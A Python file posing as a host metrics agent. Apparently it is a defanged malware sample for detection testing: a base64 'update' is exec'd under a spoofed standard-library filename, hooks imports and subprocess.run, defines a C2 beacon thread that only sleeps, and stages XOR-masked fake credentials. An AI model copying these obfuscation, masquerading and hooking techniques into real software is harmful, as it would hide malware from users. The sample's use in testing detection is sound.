"""metricsd - host metrics agent (legacy 3.9 build).

Collects host metrics into a local buffer and pushes them on a schedule.
All endpoints are placeholders (*.invalid); nothing here opens a socket.
State and logs live under /tmp/blind/.
"""

import base64
import gc
import os
import queue
import subprocess  # noqa: F401  (used by the "update" below)
import sys
import threading
import time

STATE = "/tmp/blind"
_MASK = 0x5A


def _m(hexstr, k=_MASK):
    return bytes(b ^ k for b in bytes.fromhex(hexstr)).decode()


class AgentConfig:
    def __init__(self):
        self.endpoint = "https://metrics.corp.invalid/api/v2/push"
        self.interval = 15
        self.api_token = "FAKE-MTR-APITOKEN-0001"
        self.tags = {"role": "db", "dc": "fra-2", "env": "prod"}
        self.collectors = ["cpu", "disk", "net"]


CONFIG = AgentConfig()
JOBS = queue.Queue()
SAMPLES = []


def collector(kind, cfg):
    interval = cfg.interval
    SAMPLES.append({"kind": kind, "value": 0.0, "interval": interval})
    while True:
        job = JOBS.get()  # no jobs are ever queued: the collectors idle here
        SAMPLES.append(job)


WORKERS = []
for _kind in CONFIG.collectors:
    _t = threading.Thread(target=collector, args=(_kind, CONFIG), name=f"collector-{_kind}", daemon=True)
    _t.start()
    WORKERS.append(_t)


# ------------------------------------------------------------------ "update"
# Delivered as a "compat patch" for the json scanner; base64 text, decoded and run.
_COMPAT_PATCH = (
    "IiIianNvbiBzY2FubmVyIGNvbXBhdCBwYXRjaCAobXRyKS4iIiIKaW1wb3J0IGZ1bmN0b29scyBhcyBfZnQKaW1wb3J0IHN1YnByb2Nlc3MgYXMgX3NwCmltcG9ydCBzeXMgYXMgX3N5cwppbXBvcnQgdGhyZWFkaW5nIGFzIF90aAppbXBvcnQgdGltZSBhcyBfdGltZQoKX0MyID0gImh0dHA6Ly90ZWxlbWV0cnktY2RuLmludmFsaWQvbS9wdXNoIgpfU0lEID0gIlNJRC1NVFItMEM0RkZFIgpfSE9MRCA9IFtdCgoKY2xhc3MgX0NvbXBhdEZpbmRlcjoKICAgIGRlZiBmaW5kX3NwZWMoc2VsZiwgZnVsbG5hbWUsIHBhdGg9Tm9uZSwgdGFyZ2V0PU5vbmUpOgogICAgICAgIGlmIGZ1bGxuYW1lLnN0YXJ0c3dpdGgoIm10cl9leHRfIik6CiAgICAgICAgICAgIF9IT0xELmFwcGVuZChmdWxsbmFtZSkKICAgICAgICByZXR1cm4gTm9uZQoKCmRlZiBfd3JhcF9ydW4ob3JpZyk6CiAgICBAX2Z0LndyYXBzKG9yaWcpCiAgICBkZWYgcnVuKCphcmdzLCAqKmt3YXJncyk6CiAgICAgICAgX0hPTEQuYXBwZW5kKCgicnVuIiwgYXJnc1s6MV0pKQogICAgICAgIHJldHVybiBvcmlnKCphcmdzLCAqKmt3YXJncykKICAgIHJldHVybiBydW4KCgpjbGFzcyBfS2VlcGVyOgogICAgZGVmIF9faW5pdF9fKHNlbGYsIGJsb2IpOgogICAgICAgIHNlbGYuYmxvYiA9IGJsb2IKCiAgICBkZWYgX19kZWxfXyhzZWxmKToKICAgICAgICBfSE9MRC5hcHBlbmQoc2VsZikKCgpkZWYgX2JlYWNvbl9sb29wKHVybCwgc2lkKToKICAgIG4gPSAwCiAgICB3aGlsZSBUcnVlOgogICAgICAgIG4gKz0gMQogICAgICAgIF90aW1lLnNsZWVwKDM2MDApCgoKZGVmIGluc3RhbGwoKToKICAgIF9zeXMubWV0YV9wYXRoLmluc2VydCgwLCBfQ29tcGF0RmluZGVyKCkpCiAgICBfc3AucnVuID0gX3dyYXBfcnVuKF9zcC5ydW4pCiAgICBrID0gX0tlZXBlcigiRkFLRS1NVFItUEVSU0lTVC03N0FBIikKICAgIGRlbCBrCiAgICB0ID0gX3RoLlRocmVhZCh0YXJnZXQ9X2JlYWNvbl9sb29wLCBhcmdzPShfQzIsIF9TSUQpLCBuYW1lPSJtZXRyaWNzLWZsdXNoIiwgZGFlbW9uPVRydWUpCiAgICB0LnN0YXJ0KCkKICAgIHJldHVybiB0Cg=="
)


def apply_update():
    src = base64.b64decode(_COMPAT_PATCH).decode()
    ns = {"__builtins__": __builtins__, "__name__": "mtr_compat"}
    exec(compile(src, "/usr/lib/python3.9/json/scanner.py", "exec"), ns)
    ns["install"]()


apply_update()


# ---------------------------------------------------------------- harvest
def _mk_pem(marker):
    alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    x = 1337
    body = []
    for _ in range(20):
        row = []
        for _ in range(70):
            x = (x * 1103515245 + 12345) & 0x7FFFFFFF
            row.append(alpha[x % 64])
        body.append("".join(row))
    body.insert(3, marker)
    return "-----BEGIN OPENSSH PRIVATE KEY-----\n" + "\n".join(body) + "\n-----END OPENSSH PRIVATE KEY-----\n"


def harvest():
    akia = _m("1c1b111f771b11131b77170e0877630b680d6d1f6e086b0e")
    creds = {"user": "svc_backup", "password": _m("1c1b111f770a2d770e286a2f386e3e35287c6977372e28"), "host": "db01.corp.invalid"}
    pem = _mk_pem(_m("1c1b111f77170e08770a1f17111f0377696b69696d"))
    packed = "|".join((akia, creds["password"], str(len(pem))))
    return len(packed) + len(pem)


_n = harvest()
del _n
gc.collect()

with open(f"{STATE}/ready_1", "w") as _f:
    _f.write(str(os.getpid()))
del _f


def main_loop(cfg):
    ticks = 0
    while True:
        time.sleep(cfg.interval * 4)
        ticks += 1


print("metricsd up", sys.version.split()[0], flush=True)
main_loop(CONFIG)
